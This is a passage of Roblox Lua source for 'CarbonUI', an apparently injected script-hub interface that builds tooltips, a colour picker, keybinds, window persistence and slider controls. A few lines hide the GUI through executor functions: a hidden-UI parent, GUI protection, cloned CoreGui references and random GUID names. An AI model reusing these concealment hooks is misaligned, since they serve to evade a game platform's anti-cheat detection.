        local fy = math.clamp((ptr.Position.Y - ap.Y) / as.Y, 0, 1)
        onDrag(fx, fy)
      end,
    }
    trackConn(area.InputBegan:Connect(function(input)
      if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        pointerTrackers[binding] = input
        binding.fire(input)
      end
    end))
    trackConn(area.InputEnded:Connect(function(input)
      if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        pointerTrackers[binding] = nil
      end
    end))
  end

  --// Assets & Root ScreenGui
  logoTexture = (type(CarbonTheme.LogoAssetId) == "string" and CarbonTheme.LogoAssetId ~= "")
    and ("rbxassetid://" .. CarbonTheme.LogoAssetId)
    or nil
  if type(CarbonTheme.RagdollAssetId) == "string" and CarbonTheme.RagdollAssetId ~= "" then
    CarbonTheme.RagdollIcon = "rbxassetid://" .. CarbonTheme.RagdollAssetId
  end

  getUiRoot = function()
    local hui = getHuiFn and getHuiFn()
    if hui then
      return hui
    end
    local cg = cloneRef(game:GetService("CoreGui"))
    return cg or localPlayer:WaitForChild("PlayerGui")
  end

  sessionTag = httpService:GenerateGUID(false):gsub("%-", ""):sub(1, 8)
  do
    local t0 = os.clock()
    carbonGui = makeUI("ScreenGui", {
      Name = httpService:GenerateGUID(false),
      ResetOnSpawn = false,
      ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
      IgnoreGuiInset = true,
      DisplayOrder = 999,
    })
    if protectGuiFn then
      protectedCall(function() protectGuiFn(carbonGui) end)
    end
    carbonGui.Parent = getUiRoot()
    carbonState.screenGui = carbonGui
    profiler.Build.ScreenGuiMs = (os.clock() - t0) * 1000
  end

  --// Scaled viewport canvas
  uiRoot = makeUI("Frame", {
    BackgroundTransparency = 1,
    Size = UDim2.fromScale(1, 1),
    Parent = carbonGui,
  })
  uiScale = makeUI("UIScale", { Scale = 1, Parent = uiRoot })

  do
    local updateScale = profiler:Wrap("UI scaling", function()
      local view = getViewport()
      local sc = math.clamp(math.min(view.X / 1280, view.Y / 720), 0.65, 1.1)
      uiScale.Scale = sc
      uiRoot.Size = UDim2.fromOffset(view.X / sc, view.Y / sc)
      scheduleLayoutClamp()
    end, "sync")
    updateScale()
    local viewConn = nil
    local function hookCamera()
      if viewConn then
        viewConn:Disconnect()
      end
      if workspace.CurrentCamera then
        viewConn = trackConn(workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"):Connect(updateScale))
      end
      updateScale()
    end
    hookCamera()
    trackConn(workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(hookCamera))
  end

  --// =========================================================================
  --// CarbonUI Public API
  --// =========================================================================
  CarbonUI = { Profile = profiler }
  env.CarbonUI = CarbonUI

  function CarbonUI:SetSeeThrough(pct)
    setSeeThroughPercent(pct)
  end

  function CarbonUI:SolidSurface(obj)
    return markSolidSurface(obj)
  end

  function CarbonUI:SetMinSize(frame, w, h)
    carbonState.minSizes[frame] = { w, h }
    scheduleLayoutClamp()
  end

  local function refreshAllThemeBindings()
    for i = 1, #carbonState.themeBindings do
      local rec = carbonState.themeBindings[i]
      if rec[1] and rec[1].Parent then
        rec[1][rec[2]] = CarbonTheme[rec[3]]
      end
    end
    for i = 1, #carbonState.gradients do
      local g = carbonState.gradients[i]
      if g[1] and g[1].Parent then
        g[1].Color = getGradientColors(g[2])
        if g[2] == "shimmer" and g[1].Enabled then
          g[1].Parent.TextColor3 = colorWhite
        end
      end
    end
    for i = 1, #carbonState.dropdownRefreshers do
      carbonState.dropdownRefreshers[i]()
    end
  end

  local noBindMode = true
  function CarbonUI:SetNoBind(val)
    noBindMode = val and true or false
  end

  function CarbonUI:SetAccent(col)
    CarbonTheme.Accent = col
    refreshAllThemeBindings()
    if persistState then
      persistState()
    end
  end

  function CarbonUI:SetAccent2(col)
    CarbonTheme.Accent2 = col
    refreshAllThemeBindings()
    if persistState then
      persistState()
    end
  end

  function CarbonUI:GetFonts()
    local list = {}
    for i = 1, #fontPresets do
      list[i] = fontPresets[i].Name
    end
    return list
  end

  function CarbonUI:GetFont()
    return CarbonTheme.FontFamily
  end

  function CarbonUI:SetFont(fontName)
    local preset = nil
    for i = 1, #fontPresets do
      if fontPresets[i].Name == fontName then
        preset = fontPresets[i]
        break
      end
    end
    if not preset then
      return false
    end
    currentFont = preset
    CarbonTheme.Font = preset.reg
    CarbonTheme.FontMed = preset.med
    CarbonTheme.FontBold = preset.bold
    CarbonTheme.FontBlack = preset.black
    CarbonTheme.FontFamily = preset.Name
    refreshFontStyles()
    for lbl, role in next, fontBindings, nil do
      if lbl and lbl.Parent then
        applyFontToLabel(lbl, preset[role] or preset.reg)
      end
    end
    return true
  end

  function CarbonUI:LoadKeybinds(saved)
    if type(saved) ~= "table" then
      return
    end
    if saved.__format == 2 then
      for k, kcName in next, saved, nil do
        if k ~= "__format" and keyCodes[kcName] then
          carbonState.keybindData[k] = keyCodes[kcName]
        end
      end
      return
    end
    local grouped, plain = {}, {}
    for k, v in next, saved, nil do
      local base, idx = tostring(k):match("^(.-)#(%d+)$")
      if base and idx and base ~= "" then
        grouped[base] = grouped[base] or {}
        grouped[base][#grouped[base] + 1] = { n = tonumber(idx), key = v }
      else
        plain[k] = v
      end
    end
    for k, v in pairs(plain) do
      if keyCodes[v] then
        carbonState.keybindData[k] = keyCodes[v]
      end
    end
    for k, arr in pairs(grouped) do
      table.sort(arr, function(a, b) return a.n < b.n end)
      for i = 1, #arr do
        if keyCodes[arr[i].key] then
          carbonState.keybindData[k .. "#" .. i] = keyCodes[arr[i].key]
        end
      end
    end
  end

  function CarbonUI:GetKeybinds()
    local out = { __format = 2 }
    for i = 1, #carbonState.keyBindings do
      local b = carbonState.keyBindings[i]
      if b.name and b.key then
        out[b.name] = b.key.Name
      end
    end
    return out
  end

  function CarbonUI:ApplyLiveConfig(cfgTable, force)
    if type(cfgTable) ~= "table" then
      return
    end
    local batchSize = userInput.TouchEnabled and not userInput.MouseEnabled and 4 or math.huge
    for i = 1, #carbonState.controls do
      local ctrl = carbonState.controls[i]
      local val = cfgTable[ctrl.key]
      if val ~= nil then
        if force or type(val) == "table" or ctrl.get() ~= val then
          ctrl.set(val)
        end
      end
      if i % batchSize == 0 then
        runSvc.Heartbeat:Wait()
      end
    end
  end

  function CarbonUI:GetWindows()
    local out = {}
    for winKey, ctrl in next, carbonState.windowControls, nil do
      local f = ctrl.getFrame()
      if f then
        local fullH = f:GetAttribute("CarbonHubFullH") or f.Size.Y.Offset
        out[winKey] = {
          pos = { f.Position.X.Scale, f.Position.X.Offset, f.Position.Y.Scale, f.Position.Y.Offset },
          size = { f.Size.X.Offset, fullH },
          visible = ctrl.getVisible() and true or false,
        }
      end
    end
    for winKey, saved in next, carbonState.savedWindows, nil do
      if out[winKey] == nil then
        out[winKey] = {
          pos = saved.pos and table.clone(saved.pos),
          size = saved.size and table.clone(saved.size),
          visible = saved.visible,
        }
      end
    end
    return out
  end

  function CarbonUI:LoadWindows(saved)
    if type(saved) ~= "table" then
      return
    end
    carbonState.savedWindows = saved
    for winKey, info in next, saved, nil do
      local ctrl = carbonState.windowControls[winKey]
      if ctrl then
        if info.visible ~= nil then
          ctrl.setVisible(info.visible and true or false)
        end
        local f = ctrl.getFrame()
        if f then
          if info.pos then
            f.Position = UDim2.new(info.pos[1], info.pos[2], info.pos[3], info.pos[4])
          end
          if info.size and info.size[1] and info.size[1] > 0 then
            local w = info.size[1]
            local h = info.size[2] or 410
            if winKey == "CarbonHubMain" then
              w = math.max(w, 460)
              h = math.max(h, 350)
            end
            f.Size = UDim2.new(0, w, 0, h)
          end
        end
      end
    end
    scheduleLayoutClamp()
  end

  function CarbonUI:SetGuiLock(locked)
    carbonState.guiLocked = locked and true or false
    for i = 1, #carbonState.guiLockCallbacks do
      carbonState.guiLockCallbacks[i](carbonState.guiLocked)
    end
  end

  function CarbonUI:OnGuiLock(fn)
    carbonState.guiLockCallbacks[#carbonState.guiLockCallbacks + 1] = fn
    fn(carbonState.guiLocked == true)
  end

  function CarbonUI:SetGuiLockHandler(fn)
    carbonState.guiLockHandler = fn
  end

  function CarbonUI:ToggleGuiLock()
    local nextState = not (carbonState.guiLocked == true)
    if carbonState.guiLockHandler then
      carbonState.guiLockHandler(nextState)
    else
      self:SetGuiLock(nextState)
    end
  end

  function CarbonUI:Destroy()
    carbonState.alive = false
    table.clear(activeDrags)
    for _, conn in next, carbonState.connections, nil do
      protectedCall(function() conn:Disconnect() end)
    end
    protectedCall(function() carbonGui:Destroy() end)
    if env and env.CarbonUI == CarbonUI then
      env.CarbonUI = nil
    end
  end

  --// Sleek Row & Tooltip Builders
  local function createControlCard(parent, height, autoHeight, borderThickness)
    local rowH = height or (userInput.TouchEnabled and 42 or 36)
    local card = makeUI("Frame", {
      Size = UDim2.new(1, 0, 0, rowH),
      AutomaticSize = autoHeight and Enum.AutomaticSize.Y or Enum.AutomaticSize.None,
      BorderSizePixel = 0,
      Parent = parent,
    })
    if autoHeight then
      makeUI("UISizeConstraint", { MinSize = Vector2.new(0, rowH), Parent = card })
      addPadding(card, CarbonTheme.Pad, CarbonTheme.Pad, 7, 7)
    else
      addPadding(card, CarbonTheme.Pad, CarbonTheme.Pad, 0, 0)
    end
    bindColor(card, "BackgroundColor3", "Inset")
    roundCorners(card, 10)
    local stroke = addBorder(card, borderThickness or 1, borderThickness and borderThickness >= 1.2)
    return card, stroke
  end

  local function createRowLabel(parent, text)
    local lbl = makeUI("TextLabel", {
      BackgroundTransparency = 1,
      Size = UDim2.new(1, -24, 1, 0),
      Font = CarbonTheme.FontMed,
      Text = text,
      TextColor3 = CarbonTheme.Text,
      TextSize = 12,
      TextXAlignment = Enum.TextXAlignment.Left,
      TextTruncate = Enum.TextTruncate.AtEnd,
      Parent = parent,
    })
    bindColor(lbl, "TextColor3", "Text")
    return lbl
  end

  --// Solid Sleek Tooltip
  local tipFrame = makeUI("Frame", {
    Name = sessionTag .. "Tip",
    Size = UDim2.new(0, 224, 0, 0),
    AutomaticSize = Enum.AutomaticSize.Y,
    Visible = false,
    BorderSizePixel = 0,
    ZIndex = 70,
    Parent = uiRoot,
  })
  bindColor(tipFrame, "BackgroundColor3", "Base")
  roundCorners(tipFrame, 10)
  addBorder(tipFrame, 1.2, true)
  addPadding(tipFrame, 9, 8, 7, 8)

  local tipLabel = makeUI("TextLabel", {
    BackgroundTransparency = 1,
    Size = UDim2.new(1, 0, 0, 0),
    AutomaticSize = Enum.AutomaticSize.Y,
    Font = CarbonTheme.Font,
    Text = "",
    TextColor3 = CarbonTheme.Text,
    TextSize = 11,
    TextWrapped = true,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextYAlignment = Enum.TextYAlignment.Top,
    ZIndex = 71,
    Parent = tipFrame,
  })
  bindColor(tipLabel, "TextColor3", "Accent")

  local activeTipOwner = nil
  local function positionTip(owner)
    local sc = math.max(uiScale.Scale, 0.01)
    local view = getViewport()
    local tipH = tipFrame.AbsoluteSize.Y / sc
    local ap = owner.AbsolutePosition
    local x = ap.X / sc
    local y = (ap.Y + owner.AbsoluteSize.Y) / sc + 8
    if y + tipH > view.Y / sc - 4 then
      y = ap.Y / sc - tipH - 6
    end
    tipFrame.Position = UDim2.fromOffset(
      math.clamp(x, 4, math.max(4, view.X / sc - 228)),
      math.max(4, y)
    )
  end

  local function showTip(owner, text)
    activeTipOwner = owner
    tipLabel.Text = text
    tipFrame.Visible = true
    positionTip(owner)
    task.spawn(function()
      for _ = 1, 4 do
        runSvc.Heartbeat:Wait()
        if not (tipFrame.Visible and activeTipOwner == owner) then
          return
        end
      end
      positionTip(owner)
    end)
  end

  local function hideTip(owner)
    if owner == nil or activeTipOwner == owner then
      activeTipOwner = nil
      tipFrame.Visible = false
    end
  end

  if userInput.TouchEnabled then
    trackConn(userInput.InputBegan:Connect(function(input)
      if input.UserInputType == Enum.UserInputType.Touch and tipFrame.Visible then
        local ap, as = tipFrame.AbsolutePosition, tipFrame.AbsoluteSize
        local p = input.Position
        if p.X < ap.X or p.X > ap.X + as.X or p.Y < ap.Y or p.Y > ap.Y + as.Y then
          hideTip(nil)
        end
      end
    end))
  end

  local function attachTooltip(target, desc, opts)
    if not desc or desc == "" then
      return
    end
    opts = opts or {}
    local function getText()
      local txt = desc
      if opts.note then
        txt = txt .. "\n" .. opts.note
      end
      if opts.flyoutFlag and opts.flyoutFlag.__hasFlyout then
        txt = txt .. (userInput.TouchEnabled and "\nHold for more options" or "\nRight-click for more options")
      end
      return txt
    end
    if userInput.TouchEnabled then
      local iconParent = opts.iconParent or target
      local pad = iconParent:FindFirstChildOfClass("UIPadding")
      if pad then
        pad.PaddingLeft = UDim.new(0, pad.PaddingLeft.Offset + 16)
      end
      local infoBtn = makeUI("TextButton", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(0, -3, 0.5, 0),
        Size = UDim2.new(0, 14, 1, 0),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = "i",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 11,
        ZIndex = 5,
        Parent = iconParent,
      })
      bindColor(infoBtn, "TextColor3", "SubText")
      local seq = 0
      trackConn(infoBtn.MouseButton1Click:Connect(function()
        if tipFrame.Visible and activeTipOwner == target then
          hideTip(target)
          return
        end
        showTip(target, getText())
        seq += 1
        local token = seq
        task.delay(4, function()
          if token == seq then
            hideTip(target)
          end
        end)
      end))
    else
      local inside, seq = false, 0
      trackConn(target.MouseEnter:Connect(function()
        inside = true
        seq += 1
        local token = seq
        task.delay(0.35, function()
          if inside and token == seq then
            showTip(target, getText())
          end
        end)
      end))
      trackConn(target.MouseLeave:Connect(function()
        inside = false
        seq += 1
        hideTip(target)
      end))
    end
  end

  --// Sleek Color Picker Modal (solid rounded panel with gradient border)
  openColorPicker = function(initialColor, onChanged)
    if carbonState.activeColorPicker then
      carbonState.activeColorPicker:Destroy()
    end
    local h, s, v = Color3.toHSV(initialColor)
    local pad = CarbonTheme.Pad
    local topY = 32 + pad
    local bottomY = topY + 124 + pad

    local modal = makeUI("Frame", {
      Name = sessionTag .. "ColorPicker",
      AnchorPoint = Vector2.new(0.5, 0.5),
      Position = UDim2.fromScale(0.5, 0.5),
      Size = UDim2.fromOffset(236, bottomY + 28 + pad),
      BorderSizePixel = 0,
      ClipsDescendants = true,
      ZIndex = 62,
      Parent = uiRoot,
    })
    carbonState.activeColorPicker = modal
    bindColor(modal, "BackgroundColor3", "Base")
    roundCorners(modal, CarbonTheme.Corner)
    addBorder(modal, 1.3, true)

    local header = makeHeaderBar(modal, 32)
    header.ZIndex = 63
    addPadding(header, pad, pad, 0, 0)
    styleAccentText(makeUI("TextLabel", {
      BackgroundTransparency = 1,
      Size = UDim2.new(1, -24, 1, 0),
      Font = CarbonTheme.FontBold,
      Text = "Color",
      TextColor3 = CarbonTheme.Text,
      TextSize = 13,
      TextXAlignment = Enum.TextXAlignment.Left,
      ZIndex = 63,
      Parent = header,
    }))
    local closeBtn = makeUI("TextButton", {
      AnchorPoint = Vector2.new(1, 0.5),
      Position = UDim2.new(1, 0, 0.5, 0),
      Size = UDim2.fromOffset(20, 20),
      BackgroundTransparency = 1,
      Font = CarbonTheme.FontBold,
      Text = "x",
      TextColor3 = CarbonTheme.SubText,
      TextSize = 13,
      ZIndex = 63,
      Parent = header,
    })
    makeDraggable(modal, header)

    local svBox = makeUI("Frame", {
      Position = UDim2.fromOffset(pad, topY),
      Size = UDim2.new(1, -(pad * 2 + 14 + pad), 0, 124),
      BackgroundColor3 = Color3.fromHSV(h, 1, 1),
      BorderSizePixel = 0,
      ZIndex = 63,
      Parent = modal,
    })
    roundCorners(svBox, 10)
    local whiteGrad = makeUI("Frame", {
      Size = UDim2.fromScale(1, 1),
      BackgroundColor3 = colorWhite,
      BorderSizePixel = 0,
      ZIndex = 63,
      Parent = svBox,
    })
    roundCorners(whiteGrad, 10)
    makeUI("UIGradient", {
      Color = ColorSequence.new(colorWhite),
      Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0), NumberSequenceKeypoint.new(1, 1) }),
      Parent = whiteGrad,
    })
    local darkGrad = makeUI("Frame", {
      Size = UDim2.fromScale(1, 1),
      BackgroundColor3 = colorBlack,
      BorderSizePixel = 0,
      ZIndex = 63,
      Parent = svBox,
    })
    roundCorners(darkGrad, 10)
    makeUI("UIGradient", {
      Rotation = 90,
      Color = ColorSequence.new(colorBlack),
      Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(1, 0) }),
      Parent = darkGrad,
    })
    local svCursor = makeUI("Frame", {
      AnchorPoint = Vector2.new(0.5, 0.5),
      Size = UDim2.fromOffset(10, 10),
      BackgroundColor3 = colorWhite,
      BorderSizePixel = 0,
      ZIndex = 64,
      Parent = svBox,
    })
    roundCorners(svCursor, 999)
    makeUI("UIStroke", { Color = colorBlack, Thickness = 1.2, Parent = svCursor })

    local hueBar = makeUI("Frame", {
      AnchorPoint = Vector2.new(1, 0),
      Position = UDim2.new(1, -pad, 0, topY),
      Size = UDim2.fromOffset(14, 124),
      BackgroundColor3 = colorWhite,
      BorderSizePixel = 0,
      ZIndex = 63,
      Parent = modal,
    })
    roundCorners(hueBar, 6)
    makeUI("UIGradient", {
      Rotation = 90,
      Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, Color3.fromHSV(0, 1, 1)),
        ColorSequenceKeypoint.new(0.16, Color3.fromHSV(0.16, 1, 1)),
        ColorSequenceKeypoint.new(0.33, Color3.fromHSV(0.33, 1, 1)),
        ColorSequenceKeypoint.new(0.5, Color3.fromHSV(0.5, 1, 1)),
        ColorSequenceKeypoint.new(0.66, Color3.fromHSV(0.66, 1, 1)),
        ColorSequenceKeypoint.new(0.83, Color3.fromHSV(0.83, 1, 1)),
        ColorSequenceKeypoint.new(1, Color3.fromHSV(1, 1, 1)),
      }),
      Parent = hueBar,
    })
    local hueMarker = makeUI("Frame", {
      AnchorPoint = Vector2.new(0.5, 0.5),
      Position = UDim2.new(0.5, 0, 0, 0),
      Size = UDim2.new(1, 4, 0, 4),
      BackgroundColor3 = colorWhite,
      BorderSizePixel = 0,
      ZIndex = 64,
      Parent = hueBar,
    })
    roundCorners(hueMarker, 3)
    makeUI("UIStroke", { Color = colorBlack, Thickness = 1, Parent = hueMarker })

    local swatch = makeUI("Frame", {
      Position = UDim2.fromOffset(pad, bottomY),
      Size = UDim2.fromOffset(38, 28),
      BackgroundColor3 = initialColor,
      BorderSizePixel = 0,
      ZIndex = 63,
      Parent = modal,
    })
    roundCorners(swatch, 10)
    addBorder(swatch, 1, true)

    local hexBox = makeUI("TextBox", {
      Position = UDim2.fromOffset(pad + 38 + pad, bottomY),
      Size = UDim2.new(1, -(pad * 2 + 38 + pad), 0, 28),
      Font = CarbonTheme.FontBold,
      Text = "",
      TextColor3 = CarbonTheme.Text,
      TextSize = 12,
      ClearTextOnFocus = false,
      BorderSizePixel = 0,
      ZIndex = 63,
      Parent = modal,
    })
    markSolidSurface(hexBox)
    bindColor(hexBox, "BackgroundColor3", "Inset")
    roundCorners(hexBox, 8)
    addBorder(hexBox, 1, true)

    local function syncColor(fireCb)
      local c = Color3.fromHSV(h, s, v)
      svBox.BackgroundColor3 = Color3.fromHSV(h, 1, 1)
      svCursor.Position = UDim2.new(s, 0, 1 - v, 0)
      hueMarker.Position = UDim2.new(0.5, 0, h, 0)
      swatch.BackgroundColor3 = c
      hexBox.Text = string.format("#%02X%02X%02X", math.floor(c.R * 255 + 0.5), math.floor(c.G * 255 + 0.5), math.floor(c.B * 255 + 0.5))
      if fireCb and onChanged then
        onChanged(c)
      end
    end

    attachPointerDrag(svBox, function(fx, fy)
      s, v = fx, 1 - fy
      syncColor(true)
    end)
    attachPointerDrag(hueBar, function(_, fy)
      h = fy
      syncColor(true)
    end)
    trackConn(hexBox.FocusLost:Connect(function()
      local raw = hexBox.Text:gsub("#", "")
      if #raw == 6 then
        local r, g, b = tonumber(raw:sub(1, 2), 16), tonumber(raw:sub(3, 4), 16), tonumber(raw:sub(5, 6), 16)
        if r and g and b then
          h, s, v = Color3.toHSV(Color3.fromRGB(r, g, b))
          syncColor(true)
          return
        end
      end
      syncColor(false)
    end))
    trackConn(closeBtn.MouseButton1Click:Connect(function()
      if carbonState.activeColorPicker == modal then
        carbonState.activeColorPicker = nil
      end
      modal:Destroy()
    end))
    syncColor(false)
    return modal
  end

  --// Control Attachment Mixin
  local createToggleControl, createFlyoutWindow
  local function registerCfgBinding(cfgKey, getter, setter)
    if cfgKey then
      carbonState.controls[#carbonState.controls + 1] = { key = cfgKey, get = getter, set = setter }
    end
  end

  local controlMixin = {}
  function controlMixin.attach(target, getContainerFn)
    function target:AddLabel(text)
      local txt = text or "Label"
      local card = createControlCard(getContainerFn(), nil, true)
      card:SetAttribute("CarbonSearchText", string.lower(txt))
      local lbl = makeUI("TextLabel", {
        BackgroundTransparency = 1,
        Size = UDim2.new(1, 0, 0, 0),
        AutomaticSize = Enum.AutomaticSize.Y,
        Font = CarbonTheme.Font,
        Text = txt,
        TextColor3 = CarbonTheme.SubText,
        TextSize = 12,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextWrapped = true,
        Parent = card,
      })
      bindColor(lbl, "TextColor3", "SubText")
      return {
        Instance = card,
        Set = function(_, val)
          lbl.Text = val
          card:SetAttribute("CarbonSearchText", string.lower(tostring(val)))
        end,
        Get = function() return lbl.Text end,
      }
    end

    function target:AddToggle(opts)
      return createToggleControl(getContainerFn(), opts)
    end

    function target:AddButton(opts)
      opts = opts or {}
      local baseText = opts.Text or "Button"
      local card = createControlCard(getContainerFn(), 34, false, 1.2)
      card.Name = "CarbonHubButton"
      card:SetAttribute("CarbonSearchText", string.lower(baseText))
      attachTooltip(card, opts.Desc, {
        note = (not opts.NoBind and not userInput.TouchEnabled) and "Right-click to bind a key" or nil,
      })

      local accentBar = makeUI("Frame", {
        AnchorPoint = Vector2.new(0, 0.5),
        Position = UDim2.new(0, -CarbonTheme.Pad + 2, 0.5, 0),
        Size = UDim2.new(0, 3, 0.52, 0),
        BorderSizePixel = 0,
        Parent = card,
      })
      bindColor(accentBar, "BackgroundColor3", "Accent")
      roundCorners(accentBar, 999)

      local lbl = makeUI("TextLabel", {
        BackgroundTransparency = 1,
        Position = UDim2.fromOffset(10, 0),
        Size = UDim2.new(1, -28, 1, 0),
        Font = CarbonTheme.FontMed,
        Text = baseText,
        TextColor3 = CarbonTheme.Text,
        TextSize = 12,
        TextTruncate = Enum.TextTruncate.AtEnd,
        TextXAlignment = Enum.TextXAlignment.Left,
        Parent = card,
      })
      bindColor(lbl, "TextColor3", "Text")

      local chevron = makeUI("TextLabel", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, -2, 0.5, -1),
        Size = UDim2.fromOffset(14, 16),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = "›",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 15,
        TextXAlignment = Enum.TextXAlignment.Right,
        Parent = card,
      })
      bindColor(chevron, "TextColor3", "SubText")

      local hit = makeUI("TextButton", {
        Name = "ButtonHitArea",
        BackgroundTransparency = 1,
        Size = UDim2.fromScale(1, 1),
        Text = "",
        Parent = card,
      })
      hit:SetAttribute("CarbonHubDisabled", opts.Disabled == true)
      hit.Active = opts.Disabled ~= true
      lbl.TextTransparency = opts.Disabled and 0.5 or 0
      chevron.TextTransparency = opts.Disabled and 0.65 or 0.15
      attachButtonFeedback(card, hit)

      trackConn(hit.MouseButton1Click:Connect(function()
        if not hit:GetAttribute("CarbonHubDisabled") and opts.Callback then
          opts.Callback()
        end
      end))

      if not opts.NoBind then
        local bindKeyName = nil
        if opts.Text then
          carbonState.keybindCounts[opts.Text] = (carbonState.keybindCounts[opts.Text] or 0) + 1
          bindKeyName = opts.Text .. "#" .. carbonState.keybindCounts[opts.Text]
        end
        local entry = {
          key = nil,
          fn = function()
            if not hit:GetAttribute("CarbonHubDisabled") and opts.Callback then
              opts.Callback()
            end
          end,
          name = bindKeyName,
        }
        carbonState.keyBindings[#carbonState.keyBindings + 1] = entry
        if bindKeyName and carbonState.keybindData[bindKeyName] then
          entry.key = carbonState.keybindData[bindKeyName]
          lbl.Text = baseText .. "  [" .. entry.key.Name:sub(1, 4) .. "]"
        end

        local waiting, cancelFn = false, nil
        trackConn(hit.MouseButton2Click:Connect(function()
          if waiting then
            cancelFn()
            return
          end
          waiting = true
          lbl.Text = baseText .. "  [...]"
          cancelFn = listenForKey(function(kc, timedOut)
            waiting, cancelFn = false, nil
            if timedOut then
              lbl.Text = entry.key and (baseText .. "  [" .. entry.key.Name:sub(1, 4) .. "]") or baseText
            elseif kc == nil then
              entry.key = nil
              lbl.Text = baseText
              if opts.Text then
                carbonState.keybindData[opts.Text] = nil
              end
              if persistState then persistState() end
            else
              entry.key = kc
              lbl.Text = baseText .. "  [" .. kc.Name:sub(1, 4) .. "]"
              if opts.Text then
                carbonState.keybindData[opts.Text] = kc
              end
              if persistState then persistState() end
            end
          end)
        end))
      end

      return {
        Instance = card,
        SetEnabled = function(_, enabled)
          hit:SetAttribute("CarbonHubDisabled", not enabled)
          hit.Active = enabled == true
          lbl.TextTransparency = enabled and 0 or 0.5
        end,
        Set = function(_, val)
          baseText = val
          lbl.Text = val
        end,
        Get = function() return lbl.Text end,
        Fire = function()
          if not hit:GetAttribute("CarbonHubDisabled") and opts.Callback then
            opts.Callback()
          end
        end,
      }
    end

    function target:AddTextbox(opts)
      opts = opts or {}
      local txt = opts.Text or "Textbox"
      local card = createControlCard(getContainerFn(), nil, false)
      card:SetAttribute("CarbonSearchText", string.lower(txt))
      createRowLabel(card, txt).Size = UDim2.new(1, -124, 1, 0)
      attachTooltip(card, opts.Desc)

      local box = makeUI("TextBox", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, 0, 0.5, 0),
        Size = UDim2.new(0, 116, 0, 22),
        BackgroundColor3 = CarbonTheme.Base,
        Font = CarbonTheme.Font,
        Text = opts.Default or "",
        PlaceholderText = opts.Placeholder or "",
        PlaceholderColor3 = CarbonTheme.SubText,
        TextColor3 = CarbonTheme.Text,
        TextSize = 11,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd,
        ClipsDescendants = true,
        ClearTextOnFocus = false,
        BorderSizePixel = 0,
        Parent = card,
      })
      bindColor(box, "BackgroundColor3", "Base")
      bindColor(box, "TextColor3", "Text")
      roundCorners(box, 8)
      local boxStroke = addBorder(box)
      addPadding(box, 6, 6, 0, 0)

      trackConn(box.Focused:Connect(function()
        box.TextTruncate = Enum.TextTruncate.None
        boxStroke.Color = CarbonTheme.Accent
      end))
      trackConn(box.FocusLost:Connect(function()
        box.TextTruncate = Enum.TextTruncate.AtEnd
        boxStroke.Color = CarbonTheme.Stroke
        if opts.Callback then
          opts.Callback(box.Text)
        end
        if persistState then
          persistState()
        end
      end))

      registerCfgBinding(opts.Cfg, function() return box.Text end, function(val)
        box.Text = tostring(val)
      end)

      return {
        Instance = card,
        Set = function(_, val) box.Text = val end,
        Get = function() return box.Text end,
      }
    end

    function target:AddSlider(opts)
      opts = opts or {}
      local txt = opts.Text or "Slider"
      local minVal = tonumber(opts.Min) or 0
      local maxVal = tonumber(opts.Max) or 100
      if maxVal < minVal then
        minVal, maxVal = maxVal, minVal
      end
      local decimals = math.clamp(math.floor(tonumber(opts.Decimals) or 0), 0, 6)
      local scalePow = 10 ^ decimals
      local step = tonumber(opts.Step)
      if not step or step <= 0 then
        step = 1 / scalePow
      end

      local rowH = userInput.TouchEnabled and 60 or 52
      local card = createControlCard(getContainerFn(), rowH, false)
      card.Name = "CarbonHubSlider"
      card:SetAttribute("CarbonSearchText", string.lower(txt))
      attachTooltip(card, opts.Desc)

      local lbl = makeUI("TextLabel", {
        Name = "SliderLabel",
        BackgroundTransparency = 1,
        Position = UDim2.fromOffset(0, 6),
        Size = UDim2.new(1, -74, 0, 18),
        Font = CarbonTheme.FontMed,
        Text = txt,
        TextColor3 = CarbonTheme.Text,
        TextSize = 12,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd,
        Parent = card,
      })
      bindColor(lbl, "TextColor3", "Text")

      local valBox = makeUI("TextBox", {
        Name = "SliderValue",
        AnchorPoint = Vector2.new(1, 0),
        Position = UDim2.new(1, 0, 0, 5),
        Size = UDim2.fromOffset(62, 20),
        BackgroundColor3 = CarbonTheme.Base,
        BorderSizePixel = 0,
        Font = CarbonTheme.FontBold,
        Text = "",
        TextSize = 11,
        TextColor3 = CarbonTheme.Accent,
        TextXAlignment = Enum.TextXAlignment.Center,
        ClearTextOnFocus = false,
        Parent = card,
      })
      bindColor(valBox, "BackgroundColor3", "Base")
      bindColor(valBox, "TextColor3", "Accent")
      roundCorners(valBox, 7)
      addBorder(valBox)

      local track = makeUI("Frame", {
        Name = "SliderTrack",
        Position = UDim2.new(0, 4, 1, -15),
        Size = UDim2.new(1, -8, 0, 6),
        BackgroundColor3 = CarbonTheme.Base,
        BorderSizePixel = 0,
        Parent = card,
      })
      bindColor(track, "BackgroundColor3", "Base")
      roundCorners(track, 999)

      local fill = makeUI("Frame", {
        Name = "SliderFill",
        Size = UDim2.fromScale(0, 1),
        BackgroundColor3 = colorWhite,
        BorderSizePixel = 0,
        Parent = track,
      })
      roundCorners(fill, 999)
      registerGradient(makeUI("UIGradient", {
        Color = getGradientColors("edge"),
        Rotation = 0,
        Parent = fill,
      }), "edge")

      local thumb = makeUI("Frame", {
        Name = "SliderThumb",
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.fromScale(0, 0.5),
